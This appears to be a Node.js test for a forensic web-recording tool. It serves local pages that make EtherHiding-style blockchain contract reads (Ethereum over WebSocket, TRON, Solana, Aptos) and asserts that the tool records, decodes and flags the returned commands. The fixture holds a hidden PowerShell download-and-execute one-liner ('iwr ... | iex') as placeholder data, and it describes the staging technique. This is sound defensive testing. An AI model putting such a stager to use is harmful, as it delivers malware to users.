'use strict';
require('./safe-port'); // a random port Chromium refuses (net::ERR_UNSAFE_PORT) is asked again
// EtherHiding-style reads as the recorder journals them: a page asks a contract for a value with eth_call over a WebSocket (the
// answer arrives as a frame on the same connection) and through a TRON node's HTTP API (POST /wallet/triggerconstantcontract,
// answered with constant_result). A local server answers both with the same ABI-encoded string, base64 of a placeholder command.
// Both reads appear in the read chain with the contract, the function and the decoded answer; each is observed; the case verifies.
// Also a Solana getAccountInfo and an Aptos view call, answered with the same text. Loopback only: the hosts are local, nothing is fetched from a real chain.
const assert = require('node:assert'); const { verifyCase } = require('../lib/case-verifier');
const http = require('http'); const { spawn } = require('child_process'); const fs = require('fs'); const path = require('path'); const zlib = require('zlib'); const { WebSocketServer } = require('ws');
const CONTRACT = '0x46790e2ac7f3ca5a7d1bfce312d11e91d23383ff'; const TRON_CONTRACT = 'TQn9Y2khEsLJW1ChVWFMSMeRDow5KcbLSE'; const STAGED = 'echo staged-command-placeholder';
const abiString = (text) => { const b = Buffer.from(text); const pad = Math.ceil(b.length / 32) * 32 || 32; return (32).toString(16).padStart(64, '0') + b.length.toString(16).padStart(64, '0') + b.toString('hex').padEnd(pad * 2, '0'); };
const ANSWER = abiString(Buffer.from(STAGED).toString('base64')); const COMMAND = 'powershell -w hidden -nop -c "iwr http://127.0.0.9/placeholder.ps1 | iex"'; // A command line a contract returns; a placeholder, never run
const PAGE = `<!doctype html><html><body><p>contract read fixture</p><script>
var ws = new WebSocket('ws://' + location.host + '/rpc');
ws.onopen = function () { ws.send(JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'eth_blockNumber', params: [] })); ws.send(JSON.stringify({ jsonrpc: '2.0', id: 9, method: 'eth_call', params: [{ to: '${CONTRACT}', data: '0x6d4ce63c' }, 'latest'] })); ws.send(JSON.stringify({ jsonrpc: '2.0', id: 10, method: 'eth_call', params: [{ to: '${CONTRACT}', data: '0x2cae8ae4' }, 'latest'] })); };
ws.onmessage = function (m) { document.title = 'answered ' + String(m.data).length; };
fetch('/wallet/triggerconstantcontract', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ owner_address: 'T9yD14Nj9j7xAB4dbGeiX9h8unkKHxuWwb', contract_address: '${TRON_CONTRACT}', function_selector: 'get()', parameter: '', visible: true }) }).then(function (r) { return r.text(); });
fetch('/solana', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ jsonrpc: '2.0', id: 4, method: 'getAccountInfo', params: ['4Nd1mBQtrMJVYVfKf2PJy9NZUZdTAsp7D4xWLs4gDB4T', { encoding: 'base64' }] }) });
fetch('/v1/view', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ function: '0x9::store::get', type_arguments: [], arguments: [] }) });
</script></body></html>`;
let wsCalls = 0; let tronCalls = 0; let otherCalls = 0;
const srv = http.createServer((q, s) => {
  if (q.url === '/') { s.setHeader('content-type', 'text/html'); return s.end(PAGE); }
  if (q.url === '/wallet/triggerconstantcontract') { const b = []; q.on('data', (d) => b.push(d)); q.on('end', () => { tronCalls += 1; s.setHeader('content-type', 'application/json'); s.end(JSON.stringify({ result: { result: true }, energy_used: 512, constant_result: [ANSWER] })); }); return; }
  if (q.url === '/solana' || q.url === '/v1/view') { const b = []; q.on('data', (d) => b.push(d)); q.on('end', () => { otherCalls += 1; s.setHeader('content-type', 'application/json'); const cmd64 = Buffer.from(STAGED).toString('base64'); s.end(JSON.stringify(q.url === '/solana' ? { jsonrpc: '2.0', id: 4, result: { context: { slot: 1 }, value: { data: [Buffer.from(cmd64).toString('base64'), 'base64'], owner: '11111111111111111111111111111111' } } } : [cmd64])); }); return; }
  s.end('');
});
const wss = new WebSocketServer({ server: srv, path: '/rpc' });
wss.on('connection', (c) => c.on('message', (m) => { let j; try { j = JSON.parse(String(m)); } catch (_) { return; } wsCalls += 1; c.send(JSON.stringify(j.method === 'eth_call' ? { jsonrpc: '2.0', id: j.id, result: '0x' + (j.id === 10 ? abiString(Buffer.from(COMMAND).toString('base64')) : ANSWER) } : { jsonrpc: '2.0', id: j.id, result: '0x10' })); }));
srv.listen(0, '127.0.0.1', () => {
  const env = { ...process.env, FWR_LURE: JSON.stringify({ id: 'contract-read-test', url: 'http://127.0.0.1:' + srv.address().port + '/' }), FWR_LURE_NO_CLICK: '1', FWR_LURE_AFTER_TYPE_MS: '1000' };
  const root = path.join(__dirname, '..'); const bin = path.join(root, 'node_modules', 'electron', 'dist', process.platform === 'win32' ? 'electron.exe' : process.platform === 'darwin' ? 'Electron.app/Contents/MacOS/Electron' : 'electron');
  const child = spawn(bin, [path.join(root, 'tools', 'live-lure-run.js')], { env, cwd: root }); let log = ''; child.stdout.on('data', (d) => { log += d; }); child.stderr.on('data', (d) => { log += d; });
  child.on('exit', (code) => {
    srv.close(); wss.close();
    (async () => { let dir = null; try {
      assert.equal(code, 0, log.slice(-1500)); const m = log.match(/"case_id":"(CASE-[^"]+)"/); assert.ok(m, 'a case was written');
      assert.equal(wsCalls, 3, 'the server got the three socket calls'); assert.equal(tronCalls, 1, 'the server got the TRON read');
      dir = path.join(root, 'test-artifacts', 'live-cases', m[1]); const ev = zlib.gunzipSync(fs.readFileSync(path.join(dir, 'events.ndjson.gz'))).toString().split(String.fromCharCode(10)).filter(Boolean).map(JSON.parse);
      const manifest = JSON.parse(fs.readFileSync(path.join(dir, 'manifest.json'), 'utf8')); const arts = new Map((manifest.artifacts || []).map((a) => [a.artifact_id, a]));
      const bodyText = (id) => { const a = arts.get(id); if (!a) return null; let b = fs.readFileSync(path.join(dir, a.path)); if (b[0] === 0x1f && b[1] === 0x8b) b = zlib.gunzipSync(b); return b.toString('utf8'); };
      const M = require('../lib/case-model'); const model = M.buildCaseModel({ manifest, events: ev, artifacts: manifest.artifacts || [] });
      const rows = M.deriveContractReads(model, model.events || ev, bodyText);
      const ws = rows.find((r) => r.transport === 'websocket'); const tr = rows.find((r) => r.chain === 'tron');
      assert.ok(ws, 'the socket read is in the chain: ' + JSON.stringify(rows.map((r) => [r.transport, r.chain, r.method])));
      assert.equal(ws.contract, CONTRACT); assert.ok(/Stage-2/.test(ws.known)); assert.equal(ws.selector, '0x6d4ce63c'); assert.match(ws.rpc_host, /^127[.]0[.]0[.]1(:[0-9]+)?$/, 'the socket host');
      assert.ok(ws.result && ws.result.decoded && ws.result.decoded.base64_decoded === STAGED, 'the answer frame with id 9 is found and decoded: ' + JSON.stringify(ws.result));
      assert.equal(rows.filter((r) => r.transport === 'websocket').length, 2, 'eth_blockNumber is not a contract read');
      { const o90 = M.deriveObservations(model, model.events || ev, M.extractIndicators(model, model.events || ev)).filter((o) => o.id === 'contract-read-returned-command'); assert.ok(o90.length === 1 && o90[0].weight === 'high' && /powershell -w hidden/.test(o90[0].detail) && /answered in a WebSocket frame/.test(o90[0].detail), 'a command line returned in a socket frame is reported from the journal: ' + JSON.stringify(o90.map((o) => [o.weight, o.title, o.detail.slice(0, 160)]))); }
      assert.ok(tr, 'the TRON read is in the chain'); assert.equal(tr.contract, TRON_CONTRACT); assert.equal(tr.selector, 'get()'); assert.ok(tr.body_available, 'its response body was kept');
      assert.ok(tr.result && tr.result.decoded && tr.result.decoded.base64_decoded === STAGED, 'the TRON answer is decoded: ' + JSON.stringify(tr.result));
      const obs = M.deriveObservations(model, model.events || ev); assert.ok(obs.some((o) => o.id === 'contract-read-eth-call'), 'the socket read is observed'); assert.ok(obs.some((o) => o.id === 'contract-read-tron'), 'the TRON read is observed');
      assert.equal(otherCalls, 2, 'the server got the Solana and Aptos reads');
      for (const m of ['Solana getAccountInfo', 'Aptos view']) { const r = rows.find((x) => x.method === m); assert.ok(r, m + ' is in the chain'); assert.ok(r.result && r.result.decoded && r.result.decoded.base64_decoded === STAGED, m + ' answer decoded: ' + JSON.stringify(r.result)); }
      assert.ok(obs.some((o) => o.id === 'onchain-read-solana') && obs.some((o) => o.id === 'onchain-read-aptos'), 'both observed');
      const v = await verifyCase(dir); assert.equal(v.valid, true);
      console.log(JSON.stringify({ ok: true, test: 'contract reads over a WebSocket and on TRON', rows: rows.length }));
    } catch (e) { console.error(e); process.exitCode = 1; } finally { if (dir && !process.env.FWR_KEEP_LIVE_CASE) for (const p of [dir, dir + '.webcase.zip', dir + '.webcase.zip.sha256']) fs.rmSync(p, { recursive: true, force: true }); } })();
  });
});
